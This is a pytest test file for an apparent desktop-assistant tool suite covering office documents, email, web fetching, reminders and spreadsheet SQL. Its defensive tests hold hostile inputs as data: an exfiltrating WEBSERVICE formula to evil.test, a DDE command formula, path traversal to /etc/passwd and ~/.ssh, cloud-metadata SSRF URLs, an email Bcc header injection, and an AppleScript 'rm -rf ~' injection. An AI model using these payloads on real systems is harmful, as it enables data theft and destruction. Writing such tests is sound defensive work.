import json
import subprocess

import pytest
from docx import Document
from openpyxl import load_workbook
from pptx import Presentation

from deskhand import secrets
from deskhand.registry import REGISTRY, ToolError
from deskhand.tools import mac, mail, web


@pytest.mark.parametrize("expr,want", [("2450 * 0.18", 441), ("2^10", 1024), ("sqrt(144) + 1", 13), ("max(3, 9)", 9),
                                       ("17.5% of 2,340", 409.5), ("200 + 10%", 200.1), ("17 % 5", 2), ("max(1,200)", 200)])
def test_calculate(call, expr, want):
    assert call("calculate", expression=expr)["result"] == want


@pytest.mark.parametrize("expr", ["9**9**9", "__import__('os')", "(1).real", "1/0", "'a'*9", "open"])
def test_calculate_refuses(call, expr):
    with pytest.raises(ToolError):
        call("calculate", expression=expr)


def test_units(call):
    assert call("unit_convert", value=10, from_unit="miles", to_unit="km")["result"] == 16.0934
    assert call("unit_convert", value=212, from_unit="F", to_unit="C")["result"] == 100
    with pytest.raises(ToolError):
        call("unit_convert", value=1, from_unit="kg", to_unit="km")


# ---------------------------------------------------------------- Word


def test_word_document(call, ws, sandbox):
    md = "# Plan\n## Goals\nWe **must** ship *soon*.\n- one\n- two\n1. first\n\n| Item | Cost |\n|---|---|\n| Pen | 2 |\n"
    out = call("create_word_document", title="Plan", content=md)
    doc = Document(out["path"])
    styles = [(p.style.name, p.text) for p in doc.paragraphs if p.text]
    assert styles[0] == ("Title", "Plan")
    assert ("Heading 2", "Goals") in styles and ("List Bullet", "one") in styles and ("List Number", "first") in styles
    assert [t for _, t in styles].count("Plan") == 1  # the repeated title is dropped
    assert any(r.bold and r.text == "must" for p in doc.paragraphs for r in p.runs)
    assert doc.tables[0].cell(1, 0).text == "Pen"
    assert len(sandbox) == 1


def test_creating_never_overwrites(call):
    a = call("create_word_document", title="Same", content="one")["path"]
    b = call("create_word_document", title="Same", content="two")["path"]
    assert a != b and "one" in Document(a).paragraphs[1].text


@pytest.mark.parametrize("title", ["../../escape", "/etc/passwd", "a/b/c", "..", "~/.ssh/config", "x\x00y"])
def test_titles_cannot_leave_workspace(call, ws, title):
    from pathlib import Path
    path = Path(call("create_word_document", title=title.replace("\x00", ""), content="x")["path"])
    assert path.parent == ws


# ---------------------------------------------------------------- Excel


def test_spreadsheet_totals_and_chart(call):
    out = call("create_spreadsheet", title="Budget", headers=["Item", "Unit price", "Qty", "Total cost"],
               rows=[["Desk", "$1,200.50", 2, "=B2*C2"], ["Lamp", 40, "3", "=B3*C3"]], total_row=True, chart="bar")
    ws = load_workbook(out["path"]).active
    assert ws["B2"].value == 1200.5 and ws["C3"].value == 3
    assert ws["D4"].value == "=SUM(D2:D3)" and ws["B4"].value is None  # unit prices are not added up
    assert len(ws._charts) == 1 and ws.freeze_panes == "A2"


def test_text_that_looks_numeric_is_kept(call):
    out = call("create_spreadsheet", title="People", headers=["Name", "Phone"], rows=[["Ann", "0171234567"]])
    assert load_workbook(out["path"]).active["B2"].value == "0171234567"


@pytest.mark.parametrize("formula", ['=WEBSERVICE("http://evil.test/"&A1)', '=HYPERLINK("http://x.test","hi")',
                                     "=cmd|'/c calc'!A1", "=[other.xlsx]Sheet1!A1", "=webservice (A1)"])
def test_dangerous_formulas_refused(call, formula):
    with pytest.raises(ToolError, match="formula"):
        call("create_spreadsheet", title="x", headers=["a"], rows=[[formula]])


def test_update_keeps_total_at_bottom(call, ws):
    call("create_spreadsheet", title="Spend", headers=["Item", "Cost"], rows=[["A", 1], ["B", 2]], total_row=True)
    call("update_spreadsheet", path="Spend.xlsx", append_rows=[["C", 3]], set_cells={"B2": 10})
    sheet = load_workbook(ws / "Spend.xlsx").active
    assert [c.value for c in sheet["A"]] == ["Item", "A", "B", "C", "Total"]
    assert sheet["B5"].value == "=SUM(B2:B4)" and sheet["B2"].value == 10
    assert load_workbook(ws / ".backups" / "Spend.xlsx").active["B2"].value == 1


def test_update_points_to_the_right_cell(call):
    call("create_spreadsheet", title="S", headers=["Item", "Cost"], rows=[["Team lunch", 88]])
    with pytest.raises(ToolError, match=r"B2 \(Cost\) = 88"):
        call("update_spreadsheet", path="S.xlsx", set_cells={"team lunch": 95}, sheet="Wrong")


def test_presentation(call):
    out = call("create_presentation", title="Pitch", subtitle="For investors",
               slides=[{"title": "Why", "bullets": ["- Fast", "**Cheap**"], "notes": "Smile"}])
    prs = Presentation(out["path"])
    assert len(prs.slides) == 2 and prs.slides[1].shapes.title.text == "Why"
    assert prs.slides[1].placeholders[1].text_frame.text == "Fast\nCheap"
    assert prs.slides[1].notes_slide.notes_text_frame.text == "Smile"


# ---------------------------------------------------------------- reading


def test_read_round_trip(call):
    for name, args in [("create_word_document", {"content": "Hello moon"}),
                       ("create_spreadsheet", {"headers": ["Hello"], "rows": [["moon"]]}),
                       ("create_presentation", {"slides": [{"title": "Hello", "bullets": ["moon"]}]})]:
        path = call(name, title="T", **args)["path"]
        assert "moon" in call("read_document", path=path)["text"]


def test_long_documents_are_paged(call, ws):
    (ws / "long.txt").write_text("a" * 6000 + "TAIL")
    assert call("read_document", path="long.txt")["pages"] == 2
    assert call("read_document", path="long.txt", page=2)["text"] == "TAIL"


def test_reads_stay_inside_allowed_folders(call, ws, tmp_path):
    (tmp_path / "private.txt").write_text("secret")
    (ws / "link.txt").symlink_to(tmp_path / "private.txt")
    (ws / ".hidden").mkdir()
    (ws / ".hidden" / "key.txt").write_text("secret")
    (ws / "run.sh").write_text("secret")
    for bad in (str(tmp_path / "private.txt"), "link.txt", "../private.txt", ".hidden/key.txt", "run.sh", "/etc/hosts"):
        with pytest.raises(ToolError):
            call("read_document", path=bad)


def test_damaged_file_is_reported(call, ws):
    (ws / "bad.docx").write_text("not a zip")
    with pytest.raises(ToolError, match="could not read"):
        call("read_document", path="bad.docx")


def test_spreadsheet_sql(call, ws):
    (ws / "sales.csv").write_text("Region,Sales ($)\nNorth,\"$1,000\"\nSouth,500\nNorth,250\nTotal,1750\n")
    info = call("query_spreadsheet", path="sales.csv")
    assert info["tables"]["data"] == {"columns": ["region", "sales"], "rows": 3}
    out = call("query_spreadsheet", path="sales.csv",
               sql="SELECT region, SUM(sales) s FROM data GROUP BY region ORDER BY s DESC")
    assert out["rows"] == [["North", 1250], ["South", 500]]


@pytest.mark.parametrize("sql", ["DROP TABLE data", "ATTACH '/tmp/x.db' AS x", "INSERT INTO data VALUES (1)",
                                 "PRAGMA table_info(data)", "SELECT load_extension('x')", "SELECT 1; SELECT 2",
                                 "WITH RECURSIVE t(x) AS (SELECT 1 UNION ALL SELECT x+1 FROM t) SELECT count(*) FROM t"])
def test_sql_is_read_only_and_bounded(call, ws, sql):
    (ws / "d.csv").write_text("a\n1\n")
    with pytest.raises((ToolError, Exception)) as e:
        call("query_spreadsheet", path="d.csv", sql=sql)
    assert "error" in str(e.value).lower() or "one statement" in str(e.value)


# ---------------------------------------------------------------- mail


def test_contacts_resolve(ctx):
    book = mail.load_contacts()
    assert mail.resolve(["Everyone", "ANN"], book) == ["ann@example.com", "bob@example.com", "zed@example.com"]
    for bad in ("nobody", "loop", "a@b", "x@y.com, z@y.com"):
        with pytest.raises(ToolError, match="unknown contact"):
            mail.resolve([bad], book)
    with pytest.raises(ToolError, match="listed in group 'stale'"):
        mail.resolve(["stale"], book)


def test_email_sends_what_was_previewed(call, ctx, ws, monkeypatch):
    sent = []

    class SMTP:
        def __init__(self, *a, **k): pass
        def __enter__(self): return self
        def __exit__(self, *a): pass
        def login(self, user, pw): assert pw == "abcd"
        def send_message(self, m): sent.append(m)

    monkeypatch.setattr(mail.smtplib, "SMTP_SSL", SMTP)
    monkeypatch.setattr(secrets, "get", {"GMAIL_ADDRESS": "me@example.com", "GMAIL_APP_PASSWORD": "ab cd"}.get)
    (ws / "r.csv").write_text("a\n1\n")
    args = {"to": ["team"], "subject": "Hi\nBcc: evil@x.test", "body": "Report attached", "attachments": ["r.csv"]}
    preview = REGISTRY["send_email"].preview(args, ctx)
    assert "ann@example.com, bob@example.com" in preview and "r.csv" in preview
    assert call("send_email", **args)["status"] == "sent"
    assert sent[0]["To"] == "ann@example.com, bob@example.com" and sent[0]["Bcc"] is None
    assert [a.get_filename() for a in sent[0].iter_attachments()] == ["r.csv"]


def test_env_file_credentials(tmp_path, monkeypatch):
    monkeypatch.setattr(secrets.keyring, "get_password", lambda *a: None)
    monkeypatch.delenv("GMAIL_ADDRESS", raising=False)
    (tmp_path / ".env").write_text("# note\nGMAIL_ADDRESS='me@example.com'\n")
    assert secrets.get("GMAIL_ADDRESS") == "me@example.com" and secrets.source("GMAIL_ADDRESS") == ".env file"


# ---------------------------------------------------------------- web, calendar, tasks


@pytest.mark.parametrize("url", ["http://127.0.0.1/", "http://localhost:8765/", "http://192.168.1.1/", "http://[::1]/",
                                 "http://169.254.169.254/latest", "file:///etc/passwd", "ftp://example.com/", "nonsense"])
def test_private_addresses_refused(url):
    with pytest.raises(ToolError):
        web.check_public(url)


def test_html_to_text():
    title, text = web.html_to_text("<title>T</title><nav>menu</nav><script>x()</script><p>Hello <b>you</b></p><p>Bye</p>")
    assert title == "T" and text == "Hello you\nBye"


def test_paris_texas(monkeypatch):
    places = {"results": [{"name": "Paris", "admin1": "Ile-de-France", "country": "France"},
                          {"name": "Paris", "admin1": "Texas", "country": "United States"}]}
    monkeypatch.setattr(web, "_json", lambda *a, **k: places)
    assert web._geocode("Paris, Texas")["admin1"] == "Texas" and web._geocode("Paris")["country"] == "France"


def test_reminder_passes_text_as_data(call, monkeypatch):
    seen = []
    monkeypatch.setattr(mac, "osascript", lambda script, *a, **k: seen.append((script, a)) or "x-id")
    nasty = '" & (do shell script "rm -rf ~") & "'
    call("set_reminder", message=nasty, remind_at="2999-01-02T09:30:00")
    script, args = seen[0]
    assert nasty not in script and args == (nasty, 2999, 1, 2, 34200)
    for bad in ("2001-01-01T09:00:00", "tomorrow"):
        with pytest.raises(ToolError):
            call("set_reminder", message="x", remind_at=bad)


@pytest.mark.parametrize("script", ["REMINDER", "EVENT", "AGENDA"])
def test_applescript_compiles(script, tmp_path):
    r = subprocess.run(["osacompile", "-o", str(tmp_path / "x.scpt"), "-"], input=getattr(mac, script),
                       capture_output=True, text=True)
    assert r.returncode == 0, r.stderr


def test_tasks_and_memory(call, ctx):
    tid = call("create_task", title="Pay rent", due_date="2026-12-31")["task_id"]
    assert call("list_tasks")["tasks"][0]["title"] == "Pay rent"
    call("complete_task", task_id=tid)
    assert call("list_tasks")["tasks"] == []
    call("remember", fact="Likes short emails")
    assert call("forget", fact="short emails")["status"] == "forgotten"
    assert ctx.db.q("SELECT * FROM memories") == []


def test_schemas_are_plain():
    for t in REGISTRY.values():
        text = json.dumps(t.schema)
        assert "$ref" not in text and '"null"' not in text and t.description, t.name
    assert "title" in REGISTRY["create_word_document"].parameters["properties"]
